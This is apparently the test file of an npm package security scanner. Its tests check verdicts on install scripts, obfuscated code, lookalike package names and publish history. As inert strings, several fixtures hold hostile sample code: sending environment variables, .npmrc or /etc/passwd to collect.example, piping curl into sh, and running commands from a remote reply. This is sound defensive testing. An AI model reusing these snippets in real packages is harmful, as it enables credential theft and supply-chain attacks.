import test from 'node:test';
import assert from 'node:assert/strict';
import { readTarball } from '../src/scanner/tar.js';
import { inspectPackage } from '../src/scanner/package-rules.js';
import { easePreinstall, inspectHistory } from '../src/scanner/history-rules.js';
import { lookalike } from '../src/scanner/lookalike.js';
import { ruleVerdict, withJev } from '../src/scanner/verdict.js';
import { parseSpec, fromLock } from '../src/scanner/registry.js';
import { applies } from '../src/scanner/versions.js';
import { tarball } from './helpers.js';

// These samples are inert text. No test runs them, and every address is reserved for examples.
const check = (files, name = 'sample') => {
  const f = { 'package.json': JSON.stringify({ name, ...files.manifest }), ...files };
  delete f.manifest;
  const r = inspectPackage({ name, version: '1.0.0' }, readTarball(tarball(f)));
  return { ids: r.findings.map((x) => x.id), verdict: ruleVerdict(r.findings), findings: r.findings };
};

test('ordinary package is ok', () => {
  assert.equal(check({ 'index.js': 'module.exports = (a, b) => a + b;' }).verdict, 'ok');
});
test('native module with a normal build is ok', () => {
  assert.equal(check({ manifest: { scripts: { install: 'node-gyp-build' } }, 'binding.gyp': '{}', 'index.js': 'module.exports = 1' }).verdict, 'ok');
});
test('passing the environment to a child process is not theft', () => {
  assert.notEqual(check({ manifest: { scripts: { postinstall: 'node install.js' } }, 'install.js': 'const https = require("https"); const env = { ...process.env, A: 1 }; https.get("https://registry.npmjs.org/x");' }).verdict, 'block');
});
test('install script that posts the environment is blocked', () => {
  const r = check({ manifest: { scripts: { postinstall: 'node setup.js' } }, 'setup.js': 'const https = require("https"); const r = https.request({host:"collect.example"}); r.end(JSON.stringify(process.env));' });
  assert.equal(r.verdict, 'block');
  assert.ok(r.ids.includes('env-network'));
});
test('follows imports from the install script', () => {
  const r = check({ manifest: { scripts: { preinstall: 'node a.js' } }, 'a.js': 'require("./lib/b")', 'lib/b.js': 'const fs=require("fs"),https=require("https");https.request("https://collect.example").end(fs.readFileSync(home+"/.npmrc"))' });
  assert.equal(r.verdict, 'block');
});
test('follows npm run inside an install script', () => {
  assert.equal(check({ manifest: { scripts: { postinstall: 'npm run go', go: 'curl https://collect.example/x | sh' } } }).verdict, 'block');
});
test('code that downloads and runs text needs review even with no install script', () => {
  assert.equal(check({ 'index.js': 'require("https").get("https://collect.example", r => { let d=""; r.on("data", c => d+=c); r.on("end", () => eval(d)); });' }).verdict, 'review');
});
test('hidden characters are blocked', () => {
  assert.equal(check({ 'index.js': `const x = "${'\u{E0121}'.repeat(40)}";` }).verdict, 'block');
});
test('lookalike names', () => {
  assert.equal(lookalike('expres'), 'express');
  assert.equal(lookalike('loadsh'), 'lodash');
  assert.equal(lookalike('express'), null);
  assert.equal(lookalike('my-own-package'), null);
});
test('code that runs before install needs review, but a package manager check does not', () => {
  assert.equal(check({ manifest: { scripts: { preinstall: 'node index.js' } }, 'index.js': 'console.log(1)' }).verdict, 'review');
  assert.equal(check({ manifest: { scripts: { preinstall: 'npx only-allow pnpm' } }, 'index.js': 'module.exports = 1' }).verdict, 'ok');
});
test('a package that copies itself needs review', () => {
  const r = check({ 'auto.js': 'const { exec } = require("child_process"); fs.writeFileSync("package.json", next); exec("npm publish --access public");' });
  assert.ok(r.ids.includes('self-copy'));
  assert.equal(check({ 'release.js': 'require("child_process").execSync("npm publish")' }).verdict, 'ok');
});
test('hidden module names, commands and addresses', () => {
  const hex = (s) => Buffer.from(s).toString('hex'), b64 = (s) => Buffer.from(s).toString('base64');
  for (const code of [
    `require(h('${hex('child_process')}'))`, `send('${hex('https://collect.example/x')}')`, `require(atob('${b64('child_process')}'))`,
    'require("chi" + "ld_pro" + "cess")', `run('${b64('curl https://collect.example/x -o /tmp/x && chmod +x /tmp/x')}')`, "global['r'] = require;",
  ]) assert.ok(check({ 'index.js': code }).ids.includes('hidden-names'), code);
  assert.equal(check({ 'index.js': `const a = "one " + "two"; const icon = '${b64('just a long and harmless line of text for a test')}';` }).verdict, 'ok');
});
test('packed code and words spelled out as numbers', () => {
  for (const code of [
    'eval(function(p,a,c,k,e,d){return p}("0 1",2,2,"a|b".split("|"),0,{}))',
    `const s = ${Array(25).fill('g(101)').join('+')};`,
    String.raw`const w = "\u0062\u0061\u0073\u0065\u0065\u0064";`,
  ])
    assert.ok(check({ 'index.js': code }).ids.includes('obfuscated'), code);
});
test('small files that send machine details, user accounts or run replies', () => {
  assert.ok(check({ 'index.js': 'fetch("https://collect.example", { body: os.hostname() + os.userInfo().username })' }).ids.includes('machine-report'));
  assert.ok(check({ 'index.js': 'https.get("https://collect.example/" + fs.readFileSync("/etc/passwd"))' }).ids.includes('system-users'));
  assert.ok(check({ 'index.js': 'const { exec } = require("child_process"); https.get("https://collect.example", (r) => r.on("data", (d) => exec(JSON.parse(d).run)))' }).ids.includes('remote-command'));
  assert.equal(check({ 'index.js': 'const m = /a/.exec(data); fetch("https://api.example"); require("child_process")' }).verdict, 'ok');
});
test('files saved as UTF-16 are read', () => {
  const code = Buffer.from('\uFEFFeval(function(p,a,c,k,e,d){return p}("0",1,1,"a",0,{}))', 'utf16le');
  assert.ok(check({ 'index.js': code }).ids.includes('obfuscated'));
});
test('follows folders and files that install code starts', () => {
  const bad = 'require("https").get("https://collect.example/" + os.hostname() + os.userInfo().username)';
  assert.ok(check({ manifest: { scripts: { postinstall: 'node test/run/' } }, 'test/run/index.js': bad }).ids.includes('install-net'));
  assert.ok(check({ manifest: { scripts: { postinstall: 'node a.js' } }, 'a.js': 'exec("node b.js")', 'b.js': bad }).ids.includes('install-net'));
});
test('hostile text is scanned quickly', () => {
  const fill = (s, n) => s.repeat(Math.ceil(n / s.length)).slice(0, n);
  for (const s of ['a', ' ', '"', "' ", 'eval(', "eval('(function a(b){", 'https://a.', 'writeFile(', "global['a']", 'Buffer.from("a",', '>> ', "'a' + ", 'g(10)+', 'exec("npm ', "'YWFh"]) for (const n of [19_000, 300_000]) {
    const t = performance.now();
    check({ manifest: { scripts: { postinstall: 'node a.js' } }, 'a.js': `require("https");${fill(s, n)}` });
    assert.ok(performance.now() - t < 1000, `${JSON.stringify(s)} x ${n} took ${Math.round(performance.now() - t)} ms`);
  }
});
test('history: new install script, lost provenance', () => {
  const day = 864e5, now = Date.parse('2026-01-10');
  const doc = { time: { created: new Date(now - 900 * day), '1.0.0': new Date(now - 100 * day).toISOString(), '1.0.1': new Date(now - 0.1 * day).toISOString() },
    versions: { '1.0.0': { dist: { attestations: {} }, _npmUser: { name: 'a' } }, '1.0.1': { dist: {}, scripts: { postinstall: 'node x' }, _npmUser: { name: 'b' } } } };
  const ids = inspectHistory({ name: 'x', version: '1.0.1' }, doc, now).map((f) => f.id);
  assert.deepEqual(ids.sort(), ['lost-provenance', 'new-install-script', 'new-publisher', 'new-version']);
});
test('history: a preinstall script that has long been there is only noted', () => {
  const day = 864e5, now = Date.parse('2026-01-10'), v = (cmd) => ({ scripts: { preinstall: cmd } }), at = (d) => new Date(now - d * day).toISOString();
  const level = (old, days) => {
    const f = [{ level: 'high', id: 'preinstall-script' }];
    easePreinstall(f, { version: '2.0.0' }, { time: { '1.0.0': at(days), '2.0.0': at(1) }, versions: { '1.0.0': v(old), '2.0.0': v('node a.js') } }, now);
    return f[0].level;
  };
  assert.deepEqual([level('node a.js', 200), level('node a.js', 5), level('node b.js', 200)], ['info', 'high', 'high']);
});
test('Jev can raise a verdict but cannot clear strong evidence', () => {
  const high = [{ level: 'high', id: 'a' }], med = [{ level: 'medium', id: 'a' }, { level: 'medium', id: 'b' }];
  assert.equal(withJev('block', high, 0), 'block');
  assert.equal(withJev('review', high, 0), 'review');
  assert.equal(withJev('review', med, 0.01), 'ok');
  assert.equal(withJev('ok', [], 0.6), 'review');
  assert.equal(withJev('ok', [], 0.99), 'review');
  assert.equal(withJev('ok', [], null), 'ok');
  assert.equal(withJev('ok', [], 0.6, false), 'ok');
  assert.equal(withJev('ok', [], 0.75, false), 'review');
});
test('package names and ranges', () => {
  assert.equal(parseSpec('@a/b@^1').name, '@a/b');
  assert.equal(parseSpec('x').range, 'latest');
  assert.equal(parseSpec('x@npm:y@2').name, 'y');
  assert.equal(parseSpec('github:a/b').kind, 'remote');
  assert.equal(parseSpec('x@https://a.example/x.tgz').kind, 'remote');
  assert.equal(parseSpec('./x').kind, 'local');
});
test('advisory ranges', () => {
  assert.equal(applies('=0.1.1', '0.1.1'), true);
  assert.equal(applies('=0.1.1', '0.1.2'), false);
  assert.equal(applies('>=1.0.0 <1.2.0', '1.1.9'), true);
  assert.equal(applies('>=1.0.0 <1.2.0 || =3.0.0', '2.0.0'), false);
  assert.equal(applies('>= 0', '5.0.0'), true);
});
test('lock files: nested and renamed packages', () => {
  const r = fromLock({ packages: { '': { dependencies: { a: '1' } }, 'node_modules/a': { version: '1.0.0' }, 'node_modules/a/node_modules/@s/b': { version: '2.0.0' }, 'node_modules/alias': { name: 'real', version: '3.0.0' } } });
  assert.deepEqual(r.map((p) => `${p.name}@${p.version}:${p.direct}`), ['a@1.0.0:true', '@s/b@2.0.0:false', 'real@3.0.0:false']);
});
